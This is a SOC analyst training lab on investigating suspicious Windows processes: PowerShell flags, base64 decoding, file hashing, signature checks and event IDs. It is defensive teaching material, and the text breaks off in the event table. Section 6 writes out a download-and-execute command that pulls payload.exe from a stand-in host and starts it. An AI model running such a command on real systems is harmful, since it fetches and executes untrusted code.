# Windows Process Investigation Lab

## 1. Objective

Learn how to identify suspicious processes, investigate process relationships and analyse PowerShell execution from a SOC Analyst L1 perspective.

## 2. Process Investigation Fundamentals

A process is a running instance of a program.

Important process attributes:

| Attribute | Description |
|---|---|
| Process Name | Name of the running executable |
| Process ID (PID) | Unique identifier of a running process |
| Parent Process ID (PPID) | Identifier of the process that created it |
| Executable Path | Location of the executable |
| Command Line | Command and arguments used to launch the process |
| User Account | Account under which the process runs |

## 3. PowerShell Process Investigation

### Scenario

A Windows endpoint generates an alert involving:

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand <BASE64>
```

### Why investigate?

- ExecutionPolicy Bypass can avoid normal PowerShell execution policy restrictions.
- EncodedCommand can conceal the command from casual inspection.
- NoProfile starts PowerShell without loading the user's profile.

These parameters are suspicious in context but do not independently prove malicious activity.

## 4. Identify Running Processes

### List running processes

```powershell
Get-Process
```

### Identify PowerShell processes

```powershell
Get-Process powershell
```

### Inspect process details

```powershell
Get-CimInstance Win32_Process |
Where-Object {$_.Name -eq "powershell.exe"} |
Select-Object ProcessId, ParentProcessId, CommandLine
```

Investigate the process ID, parent process, command line and execution context.

## 5. Base64 Command Investigation

### Example encoded command

```text
V3JpdGUtT3V0cHV0ICJTb2MgQW5hbHlzdCBUZXN0Ig==
```

### Decode using PowerShell

```powershell
$encoded = "V3JpdGUtT3V0cHV0ICJTb2MgQW5hbHlzdCBUZXN0Ig=="

[System.Text.Encoding]::Unicode.GetString(
    [System.Convert]::FromBase64String($encoded)
)
```

### Expected output

```powershell
Write-Output "Soc Analyst Test"
```

Base64 is an encoding format, not encryption. Decode suspicious commands for inspection without executing them.

## 6. Suspicious Executable Download Investigation

### Example command

```powershell
Invoke-WebRequest -Uri "http://suspicious-example.com/payload.exe" -OutFile "$env:TEMP\update.exe"

Start-Process "$env:TEMP\update.exe"
```

### Investigation

- Identify the download URL.
- Determine the destination file path.
- Identify the process responsible for the download.
- Check whether the executable was launched.
- Investigate process ancestry and user context.
- Examine network activity.

A downloaded executable in the TEMP directory is not automatically malicious, but it warrants investigation.

## 7. File Integrity and Digital Signature Verification

### Calculate SHA256

```powershell
Get-FileHash "C:\Path\update.exe" -Algorithm SHA256
```

### Verify digital signature

```powershell
Get-AuthenticodeSignature "C:\Path\update.exe"
```

Investigate:
- File hash.
- Publisher.
- Signature status.
- Certificate validity.
- Threat intelligence reputation.

Unknown executables should be analysed in an isolated environment.

## 8. Relevant Windows and Sysmon Events

| Event ID | Source | Investigation purpose |
|---|---|---|
| 4688 | Windows Security | Process creation |
| 4104 | PowerShell Operational | Script block logging |
| 1 | Sysmon | Process creation |
| 3 | Sys
